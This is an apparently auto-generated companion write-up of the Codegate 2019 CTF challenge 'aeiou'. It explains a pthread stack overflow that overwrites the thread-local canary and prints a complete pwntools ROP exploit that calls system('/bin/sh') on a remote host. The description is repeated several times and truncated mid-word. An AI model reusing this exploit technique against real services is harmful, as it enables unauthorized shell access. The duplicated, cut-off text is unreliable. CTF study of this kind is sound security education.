# aeiou

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-23FF250AC373BA66`
> Repository: pwning/public-writeup
> Original path: codegate2019/aeiou/README.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2019/aeiou/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Codegate 2019
**Difficulty:** 

## Description

We are provided with a 64-bit Linux ELF binary, libc.so, and network address to exploit. The binary is a simple service with a menu. It is not PIE but it does have stack canaries. After a quick review of each menu option, we focused on "Teaching numbers" which creates a thread with a trivial stack buffer overflow: Notably, we can read up to 0x10000 bytes into a buffer that has space for only 0x1000 bytes. The stack canary would normally make exploitation of this vulnerability difficult. Since the stack overflow is in a thread created with pthread\_create, we can overflow into the thread local structure that contains the correct stack canary value and corrupt its contents. See https://bugzill

## Concept

We are provided with a 64-bit Linux ELF binary, libc.so, and network address to exploit. The binary is a simple service with a menu. It is not PIE but it does have stack canaries. After a quick review of each menu option, we focused on "Teaching numbers" which creates a thread with a trivial stack buffer overflow: Notably, we can read up to 0x10000 bytes into a buffer that has space for only 0x1000 bytes. The stack canary would normally make exploitation of this vulnerability difficult. Since the stack overflow is in a thread created with pthread\_create, we can overflow into the thread local structure that contains the correct stack canary value and corrupt its contents. See https://bugzill

## Objective

Reproduce the documented solution for aeiou and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- aeiou
- aeiou (command 2)

## Tools

python, pwntools

## Phases

### analysis: aeiou

We are provided with a 64-bit Linux ELF binary, libc.so, and network address to exploit. The binary is a simple service with a menu. It is not PIE but it does have stack canaries. After a quick review of each menu option, we focused on "Teaching numbers" which creates a thread with a trivial stack buffer overflow: Notably, we can read up to 0x10000 bytes into a buffer that has space for only 0x1000 bytes. The stack canary would normally make exploitation of this vulnerability difficult. Since th

Documented artifact:
void *__fastcall teach_numbers_thread(void *a1)
{
  unsigned __int64 v2; // [rsp+8h] [rbp-1018h]
  char s[4096]; // [rsp+10h] [rbp-1010h]
  unsigned __int64 v4; // [rsp+1018h] [rbp-8h]

  v4 = __readfsqword(0x28u);
  memset(s, 0, 0x1000uLL);
  puts("Hello!");
  puts("Let me know the number!");
  v2 = read_number();
  if ( v2 <= 0x10000 )
  {
    readn(0, (__int64)s, v2);
    puts("Thank You :)");
  }
  else
  {
    puts("Too much :(");
  }
  return 0LL;
}

**Expected:** show\_bug.

### analysis: aeiou (command 2)

We are provided with a 64-bit Linux ELF binary, libc.so, and network address to exploit. The binary is a simple service with a menu. It is not PIE but it does have stack canaries. After a quick review of each menu option, we focused on "Teaching numbers" which creates a thread with a trivial stack buffer overflow: Notably, we can read up to 0x10000 bytes into a buffer that has space for only 0x1000 bytes. The stack canary would normally make exploitation of this vulnerability difficult. Since th

```text
#!/usr/bin/env python
from pwn import *

pop_rbx_rbp_r12_r13_r14_r15 = 0x4026EA

buf  = 'A' * 0x1010
buf += ''.join(map(p64, [
    0,
    pop_rbx_rbp_r12_r13_r14_r15,
    0,
    1,
    0x603F80, # read .got
    0x10,
    0x604200, # address to store command string
    0,
    0x4026d0, # mov rdx, r13; mov rsi, r14; mov edi, r15d; call [r12 + rbx * 8]
    0, # dummy
    0,
    1,
    0x603F68, # system .got
    0,
    0,
    0x604200, # argument to system
    0x4026d0, # mov rdx, r13; mov rsi, r14; mov edi, r15d; call [r12 + rbx * 8]
]))
buf = buf.ljust(6128, 'A')

r = remote('{target_ip}', 17777)
r.readuntil('>>')
r.sendline('3')
r.readuntil('Let me know the number!')
r.sendline(str(len(buf)))
r.send(buf)
r.readuntil('Thank You :)\n')
r.send('/bin/sh'.ljust(0x10, '\0'))
r.interactive()
```

**Expected:** show\_bug.

## Source

- Repository: `pwning/public-writeup`
- Path: `codegate2019/aeiou/README.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2019/aeiou/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
